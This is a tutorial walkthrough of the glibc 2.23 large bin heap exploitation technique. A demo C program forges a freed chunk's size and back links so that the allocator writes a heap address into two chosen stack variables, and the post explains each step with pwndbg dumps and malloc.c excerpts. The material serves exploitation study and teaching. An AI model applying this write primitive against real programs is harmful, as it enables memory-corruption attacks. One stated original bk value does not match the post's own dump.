---
title: "Linux Heap Pwn: Large Bin Attacks"
description: ""
pubDatetime: 2026-04-06 14:01:15
tags: ["Pwn","Heap","Large Bin Attack"]
categories: ["Heap"]
---

## Large Bin Attack 
As the name suggests, this technique depends on large bins. A request can pass through the fastbin, small-bin, and unsorted-bin paths before reaching a large bin. It helps to understand fast bins and the unsorted bin first.

### Large Bin 
There are 63 large bins. Each covers a range of chunk sizes. The bins form six groups, each with a constant step between successive size classes.

### Inside a large chunk

The large-chunk threshold here is 512 or 1,024 bytes, depending on the architecture. Large bins manage chunks in this range.

In addition to the familiar `prev_size`, `size`, `fd`, and `bk` fields, a free chunk in a large bin has two more links, `fd_nextsize` and `bk_nextsize`.
1. These fields matter only for free large chunks.
2. `fd_nextsize` points to the first free chunk of a different size in one direction, skipping the bin header.
3. `bk_nextsize` does the same in the opposite direction.
4. **Following `fd` normally visits free large chunks in descending size order.** The additional links let the search skip runs of equal-sized chunks.


### Insertion order

Within a single bin index, the following rules apply.

1. Chunks run from largest to smallest, with the smallest next to the bin header at the end of the list.
2. For equal sizes, the order depends on when the chunks were freed.
3. Only the first chunk of each size has active `fd_nextsize` and `bk_nextsize` links. The corresponding fields in the others are zero here.
4. The largest chunk’s `bk_nextsize` points to the smallest, and the smallest chunk’s `fd_nextsize` points to the largest.


### Large Bin Attack

```c
// gcc -g -no-pie example.c -o example
#include <stdio.h>
#include <stdlib.h>

int main()
{

    unsigned long stack_var1 = 0;
    unsigned long stack_var2 = 0;

    fprintf(stderr, "stack_var1 (%p): %ld\n", &stack_var1, stack_var1);
    fprintf(stderr, "stack_var2 (%p): %ld\n\n", &stack_var2, stack_var2);

    unsigned long *p1 = malloc(0x320);
    malloc(0x20);
    unsigned long *p2 = malloc(0x400);
    malloc(0x20);
    unsigned long *p3 = malloc(0x400);
    malloc(0x20);

    free(p1);
    free(p2);

    void* p4 = malloc(0x90);

    free(p3);

    p2[-1] = 0x3f1;
    p2[0] = 0;
    p2[2] = 0;
    p2[1] = (unsigned long)(&stack_var1 - 2);
    p2[3] = (unsigned long)(&stack_var2 - 4);

    malloc(0x90);

    fprintf(stderr, "stack_var1 (%p): %p\n", &stack_var1, (void *)stack_var1);
    fprintf(stderr, "stack_var2 (%p): %p\n", &stack_var2, (void *)stack_var2);

    return 0;
}
```

Here’s what the program does.
1. Initialize `stack_var1` and `stack_var2` to zero.
2. Print their addresses, `stack_var1_addr` and `stack_var2_addr`, and their values.
3. Allocate three chunks, `p1`, `p2`, and `p3`, of sizes `0x330`, `0x410`, and `0x410`, along with three small allocations of `0x20` bytes.
4. Free `p1` and `p2`, allocate a chunk of size `0xa0`, then free `p3`. Change `size`, `fd`, `bk`, `fd_nextsize`, and `bk_nextsize` in `p2`.
5. Allocate another `0xa0`-byte chunk and print both addresses and values again.

> The layout alternates between the three chunks of interest and three guards that prevent consolidation. In order, it’s `P1`, guard, `P2`, guard, `P3`, guard.

### Inspecting the two stack variables
I stopped at line 14 to read the addresses printed for `stack_var1` and `stack_var2`.
```shell
pwndbg> c
Continuing.
stack_var1 (0x7fff88da8bb8): 0
stack_var2 (0x7fff88da8bc0): 0
```
The two addresses are `0x7fff88da8bb8` and `0x7fff88da8bc0`. Both variables hold zero.

### Inspecting the allocations
By the breakpoint at line 21, all six allocations are in place.
```shell
pwndbg> parseheap
addr                prev                size                 status              fd                bk
0x13793000          0x0                 0x330                Used                None              None
0x13793330          0x0                 0x30                 Used                None              None
0x13793360          0x0                 0x410                Used                None              None
0x13793770          0x0                 0x30                 Used                None              None
0x137937a0          0x0                 0x410                Used                None              None
0x13793bb0          0x0                 0x30                 Used                None              None
```
The three chunks of size `0x30` keep P1, P2, and P3 separate from each other and the top chunk when freed. They play no further role.

### Freeing P1 and P2

At line 24, the program has freed both chunks. The order matters here. It released P1 first and P2 second.
```shell
pwndbg> bins
fastbins
empty
unsortedbin
all: 0x13793360 —▸ 0x13793000 —▸ 0x7ef106ffab78 (main_arena+88) ◂— 0x13793360
smallbins
empty
largebins
empty
```
The unsorted bin now contains two free chunks.
![](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/figure/large_bin_attack/large_bin_attack3.png)

At `0x330` and `0x410`, both exceed the fastbin limit, so both enter the unsorted bin.
> P1 is below `0x3f0` and will eventually go into a small bin. P2 is above `0x3f0` and belongs in a large bin.

### Splitting P1 to satisfy P4
I stopped at line 26 after the call to `void* p4 = malloc(0x90);`.

```shell
pwndbg> bin
fastbins
empty
unsortedbin
all: 0x137930a0 —▸ 0x7ef106ffab78 (main_arena+88) ◂— 0x137930a0
smallbins
empty
largebins
0x400-0x430: 0x13793360 —▸ 0x7ef106ffaf68 (main_arena+1096) ◂— 0x13793360
```

There’s a lot going on behind that single call.
- The allocator removes the last chunk from the unsorted bin. That’s P1, a small chunk.
- It inserts P1 into its small bin and marks the bin as nonempty.
- It removes the new last chunk, P2, which is in the large-bin range.
- It inserts P2 into its large bin and marks that bin as nonempty.
- With the unsorted bin empty, the allocator splits P1 to satisfy the `0x90`-byte request. The remainder, `0x330 - 0xa0`, goes into the unsorted bin.

At this point we have two free chunks.
1. The unsorted bin contains a chunk of size `0x330 - 0xa0 = 0x290`.
2. A large bin contains a chunk of size `0x410`.

### Freeing P3
I stopped at line 28 after the program released P3.

```shell
pwndbg> parseheap
addr                prev                size                 status              fd                bk
0x13793000          0x0                 0xa0                 Used                None              None
0x137930a0          0x0                 0x290                Freed     0x7ef106ffab78        0x137937a0
0x13793330          0x290               0x30                 Used                None              None
0x13793360          0x0                 0x410                Freed     0x7ef106ffaf68    0x7ef106ffaf68
0x13793770          0x410               0x30                 Used                None              None
0x137937a0          0x0                 0x410                Freed         0x137930a0    0x7ef106ffab78
0x13793bb0          0x410               0x30                 Used                None              None
pwndbg> bin
fastbins
empty
unsortedbin
all: 0x137937a0 [P3] —▸ 0x137930a0 [P1_left] —▸ 0x7ef106ffab78 (main_arena+88) ◂— 0x137937a0
smallbins
empty
largebins 
0x400-0x430: 0x13793360 [P2] —▸ 0x7ef106ffaf68 (main_arena+1096) ◂— 0x13793360
```

P3 is also larger than `0x3f0` and passes through the unsorted bin first.

### Changes to the P2 header
At line 34, the program has finished changing the fields in P2. Here are the two dumps for comparison.

Before
```shell
pwndbg> x/6gx 0x13793360
0x13793360:     0x0000000000000000 [prev_size]      0x0000000000000411 [size]
0x13793370:     0x00007ef106ffaf68 [fd]      0x00007ef106ffaf68 [bk]
0x13793380:     0x0000000013793360 [fd_nextsize]      0x0000000013793360 [bk_nextsize]
```

After
```shell
pwndbg> x/6gx 0x13793360
0x13793360:     0x0000000000000000 [prev_size]      0x00000000000003f1 [size]
0x13793370:     0x0000000000000000 [now 0x0]      0x00007fff88da8ba8 [now stack_var1-0x10]
0x13793380:     0x0000000000000000 [now 0x0]      0x00007fff88da8ba0 [now stack_var2-0x20]
```

Five fields have changed.

1. `size` changed from `0x411` to `0x3f1`.
2. `fd` is zero. The example allows any value that fits in one pointer.
3. `bk` changed from `0x7ffff7dd1f68` to `stack_var1_addr - 0x10` (`0x00007fff88da8ba8`).
4. `fd_nextsize` is zero. Here too, the value fits in one pointer.
5. `bk_nextsize` now holds `stack_var2_addr - 0x20` (`0x00007fff88da8ba0`).

![](./images/largebin-attack/1.png)

The `bk` link refers to a neighboring chunk header, while `bk_nextsize` refers to the first free chunk of a different size in that direction.

- P2’s `bk` points to a supposed chunk at `stack_var1_addr - 0x10`. Call it `fake_chunk1`. Its `fd` field occupies the address of `stack_var1`. This is the location accessed as `P2->bk->fd`.
- The second supposed chunk, `fake_chunk2`, is reached through `bk_nextsize`. Its `fd_nextsize` field occupies the address of `stack_var2`. This is the location accessed as `P2->bk_nextsize->fd_nextsize`.


### How P3 enters the large bin
At line 36, `malloc(0x90)` requests another chunk of size `0xa0`. As before, the allocator removes the tail of the unsorted bin, the `0x290`-byte remainder of P1, and marks its small bin as nonempty. P3 is next. Its size of `0x410` puts it in the large-bin range.

### How the size links change `stack_var2`

The allocator identifies P3’s bin by size. Since P2 is already in that bin, the allocator compares their sizes before setting `fd_nextsize`, `bk_nextsize`, `fd`, and `bk`. Here’s the comparison in glibc 2.23’s `malloc.c`.
```c
                      while ((unsigned long) size < fwd->size)
                        {
                          fwd = fwd->fd_nextsize;
                          assert ((fwd->size & NON_MAIN_ARENA) == 0);
                        }

```
Chunks with the same bin index are ordered from largest to smallest. The loop tests whether the incoming chunk is smaller than the current one. **P2’s recorded size is now `0x3f0`**, whereas P3’s is `0x410`. Since P3 is larger, the loop body never runs.

```c
                      if ((unsigned long) size == (unsigned long) fwd->size)
                        /* Always insert in the second position.  */
                        fwd = fwd->fd;
```
The next test checks for equal sizes. That condition is false too.

```c
                      else
                        {
                          victim->fd_nextsize = fwd;
                          victim->bk_nextsize = fwd->bk_nextsize;
                          fwd->bk_nextsize = victim;
                          victim->bk_nextsize->fd_nextsize = victim;
                        }
                      bck = fwd->bk;
```
That leaves the case where P3 is larger than P2. The `else` branch inserts P3 and updates both size links. Before reading it, recall where P2’s links now lead.

- The field `P2->bk->fd` occupies `stack_var1_addr`.
- The field `P2->bk_nextsize->fd_nextsize` occupies `stack_var2_addr`.

Here’s what those assignments mean in terms of P2 and P3.

```c
                      else
                        {
                          victim->fd_nextsize = fwd; // P3's forward size link points to P2.
                          victim->bk_nextsize = fwd->bk_nextsize; // P3 takes P2's old backward size link.
                          fwd->bk_nextsize = victim; // P2's backward size link points to P3.
                          victim->bk_nextsize->fd_nextsize = victim; // The corresponding forward size link now points to P3.
                        }
                      bck = fwd->bk; // bck holds P2's backward link.
```

We can treat this like a pair of simultaneous equations. Here’s what we know.

- P2->bk_nextsize->fd_nextsize = stack_var2_addr
- P3->bk_nextsize = P2->bk_nextsize
- P3->bk_nextsize->fd_nextsize = P3

Substituting one expression into the other shows that `stack_var2` now holds the address of P3’s header.

### How the ordinary links change `stack_var1`

After updating the size links, the allocator still needs to set the ordinary `fd` and `bk` pointers.
Here `bck` is P2’s backward link and `victim` is the address of P3’s header.

```c
          mark_bin (av, victim_index);
          victim->bk = bck; // P3 takes P2's old backward link.
          victim->fd = fwd; // P3's forward link points to P2.
          fwd->bk = victim; // P2's backward link points to P3.
          bck->fd = victim; // The corresponding forward link points to P3.

```
Again, we can substitute using two known relationships.
- P2->bk->fd = stack_var1_addr
- P2->bk->fd = P3

This time, `stack_var1` ends up holding the address of P3’s header.

### Checking the result
I let the program run to completion and checked the two variables again.

```shell
pwndbg> c
Continuing.
stack_var1 (0x7fff88da8bb8): 0x137937a0
stack_var2 (0x7fff88da8bc0): 0x137937a0
[Inferior 1 (process 540) exited normally]
pwndbg>
```
Both now hold `0x137937a0`, the address of P3’s header.

## Conditions for the large-bin example

- The contents of a chunk already in a large bin can be modified.
- The chunk arriving from the unsorted bin must end up immediately next to the modified chunk in the required order.

Under these conditions, glibc can write a heap address, usually a chunk address, to a selected location. If that location is later interpreted as chunk metadata, this write can affect subsequent allocator operations.

Here’s the full excerpt from `malloc.c` showing how chunks leave the unsorted bin.

```shell
          /* remove from unsorted list */
          unsorted_chunks (av)->bk = bck;
          bck->fd = unsorted_chunks (av);

          /* Take now instead of binning if exact fit */

          if (size == nb)
            {
              set_inuse_bit_at_offset (victim, size);
              if (av != &main_arena)
                victim->size |= NON_MAIN_ARENA;
              check_malloced_chunk (av, victim, nb);
              void *p = chunk2mem (victim);
              alloc_perturb (p, bytes);
              return p;
            }

          /* place chunk in bin */

          if (in_smallbin_range (size))
            {
              victim_index = smallbin_index (size);
              bck = bin_at (av, victim_index);
              fwd = bck->fd;
            }
          else
            {
              victim_index = largebin_index (size);
              bck = bin_at (av, victim_index);
              fwd = bck->fd;

              /* maintain large bins in sorted order */
              if (fwd != bck)
                {
                  /* Or with inuse bit to speed comparisons */
                  size |= PREV_INUSE;
                  /* if smaller than smallest, bypass loop below */
                  assert ((bck->bk->size & NON_MAIN_ARENA) == 0);
                  if ((unsigned long) (size) < (unsigned long) (bck->bk->size))
                    {
                      fwd = bck;
                      bck = bck->bk;

                      victim->fd_nextsize = fwd->fd;
                      victim->bk_nextsize = fwd->fd->bk_nextsize;
                      fwd->fd->bk_nextsize = victim->bk_nextsize->fd_nextsize = victim;
                    }
                  else
                    {
                      assert ((fwd->size & NON_MAIN_ARENA) == 0);
                      while ((unsigned long) size < fwd->size)
                        {
                          fwd = fwd->fd_nextsize;
                          assert ((fwd->size & NON_MAIN_ARENA) == 0);
                        }

                      if ((unsigned long) size == (unsigned long) fwd->size)
                        /* Always insert in the second position.  */
                        fwd = fwd->fd;
                      else
                        {
                          victim->fd_nextsize = fwd;
                          victim->bk_nextsize = fwd->bk_nextsize;
                          fwd->bk_nextsize = victim;
                          victim->bk_nextsize->fd_nextsize = victim;
                        }
                      bck = fwd->bk;
                    }
                }
              else
                victim->fd_nextsize = victim->bk_nextsize = victim;
            }

          mark_bin (av, victim_index);
          victim->bk = bck;
          victim->fd = fwd;
          fwd->bk = victim;
          bck->fd = victim;

```
